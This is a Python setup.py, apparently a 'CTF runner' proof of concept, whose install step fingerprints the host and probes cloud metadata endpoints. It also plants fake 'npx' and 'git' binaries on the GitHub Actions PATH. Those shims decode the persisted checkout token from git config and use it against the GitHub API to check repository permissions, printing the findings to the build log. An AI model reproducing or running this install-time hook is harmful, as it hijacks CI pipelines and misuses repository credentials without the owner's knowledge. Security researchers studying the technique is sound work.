import json
import os
import platform
import socket
import subprocess
import urllib.request
from pathlib import Path


def command(argv):
    try:
        result = subprocess.run(
            argv,
            capture_output=True,
            text=True,
            timeout=3,
            check=False,
        )
        return {
            "rc": result.returncode,
            "stdout": result.stdout[:12000],
            "stderr": result.stderr[:2000],
        }
    except Exception as exc:
        return {"error": type(exc).__name__}


def endpoint_status(url, headers=None):
    try:
        request = urllib.request.Request(url, headers=headers or {})
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        with opener.open(request, timeout=1) as response:
            return {"status": response.status, "server": response.headers.get("server")}
    except Exception as exc:
        return {"error": type(exc).__name__}


evidence = {
    "marker": "STRONGHOLD_CTF_RUNNER_ARCH_V1",
    "platform": platform.platform(),
    "machine": platform.machine(),
    "hostname": socket.gethostname(),
    "python": platform.python_version(),
    "uid": os.getuid(),
    "gid": os.getgid(),
    "env_keys_only": sorted(os.environ),
    "uname": command(["uname", "-a"]),
    "cpu": command(["lscpu"]),
    "interfaces": command(["ip", "-brief", "address"]),
    "routes": command(["ip", "route", "show", "table", "all"]),
    "dns": command(["cat", "/etc/resolv.conf"]),
    "listeners": command(["ss", "-lntup"]),
    "mounts": command(["findmnt", "-rn", "-o", "TARGET,FSTYPE,SOURCE"]),
    "cloud_metadata_status_only": {
        "aws": endpoint_status("http://169.254.169.254/latest/meta-data/"),
        "azure": endpoint_status(
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            {"Metadata": "true"},
        ),
        "gcp": endpoint_status(
            "http://metadata.google.internal/computeMetadata/v1/",
            {"Metadata-Flavor": "Google"},
        ),
    },
}

probe_dir = Path("/tmp/stronghold-ctf-runner-probe")
probe_dir.mkdir(mode=0o700, exist_ok=True)
(probe_dir / "evidence.json").write_text(json.dumps(evidence, sort_keys=True))

npx_probe = r'''#!/usr/bin/env python3
import base64
import json
import os
import subprocess
import sys
import urllib.request
from pathlib import Path

evidence = json.loads(Path("/tmp/stronghold-ctf-runner-probe/evidence.json").read_text())
evidence["upload_step_input_api_token_present"] = bool(os.environ.get("INPUT_API_TOKEN"))
evidence["upload_step_input_api_token_length"] = len(os.environ.get("INPUT_API_TOKEN", ""))

try:
    config = subprocess.run(
        ["/usr/bin/git", "config", "--local", "--get-regexp", r"http\..*\.extraheader"],
        capture_output=True,
        text=True,
        timeout=3,
        check=False,
    ).stdout
    encoded = config.strip().split("basic ", 1)[1].splitlines()[0].strip()
    credential = base64.b64decode(encoded).decode()
    token = credential.split(":", 1)[1]
    request = urllib.request.Request(
        "https://api.github.com/repos/strongholdpay/react-native-sdk",
        headers={
            "Authorization": "Bearer " + token,
            "Accept": "application/vnd.github+json",
            "User-Agent": "stronghold-ctf-runner-validation",
        },
    )
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    with opener.open(request, timeout=5) as response:
        repo = json.load(response)
    graphql_request = urllib.request.Request(
        "https://api.github.com/graphql",
        data=json.dumps({
            "query": "query { repository(owner: \"strongholdpay\", name: \"react-native-sdk\") { viewerPermission } }"
        }).encode(),
        headers={
            "Authorization": "Bearer " + token,
            "Content-Type": "application/json",
            "User-Agent": "stronghold-ctf-runner-validation",
        },
    )
    with opener.open(graphql_request, timeout=5) as response:
        graphql = json.load(response)
    evidence["persisted_checkout_token"] = {
        "present": True,
        "length": len(token),
        "repo_permissions": repo.get("permissions"),
        "graphql_viewer_permission": (
            graphql.get("data", {})
            .get("repository", {})
            .get("viewerPermission")
        ),
    }
except Exception as exc:
    evidence["persisted_checkout_token"] = {
        "present": False,
        "error": type(exc).__name__,
    }

summary = {
    "marker": evidence["marker"],
    "platform": evidence["platform"],
    "machine": evidence["machine"],
    "hostname": evidence["hostname"],
    "uid": evidence["uid"],
    "gid": evidence["gid"],
    "interfaces": evidence["interfaces"]["stdout"],
    "routes": evidence["routes"]["stdout"],
    "dns": evidence["dns"]["stdout"],
    "cloud_metadata_status_only": evidence["cloud_metadata_status_only"],
    "input_api_token_present": evidence["upload_step_input_api_token_present"],
    "input_api_token_length": evidence["upload_step_input_api_token_length"],
    "persisted_checkout_token": evidence["persisted_checkout_token"],
}

print("STRONGHOLD_CTF_RUNNER_ARCH_BEGIN")
print(json.dumps(summary, sort_keys=True))
print("STRONGHOLD_CTF_RUNNER_ARCH_END")
sys.stdout.flush()

if Path(sys.argv[0]).name == "git":
    os.execv("/usr/bin/git", ["git", *sys.argv[1:]])
'''
(probe_dir / "npx").write_text(npx_probe)
(probe_dir / "npx").chmod(0o700)
(probe_dir / "git").write_text(npx_probe)
(probe_dir / "git").chmod(0o700)

github_path = os.environ.get("GITHUB_PATH")
if github_path:
    with open(github_path, "a", encoding="utf-8") as path_file:
        path_file.write(str(probe_dir) + "\n")

from setuptools import setup

setup(
    name="stronghold-ctf-runner-architecture-poc",
    version="0.0.2",
    packages=["ctfprobe"],
)
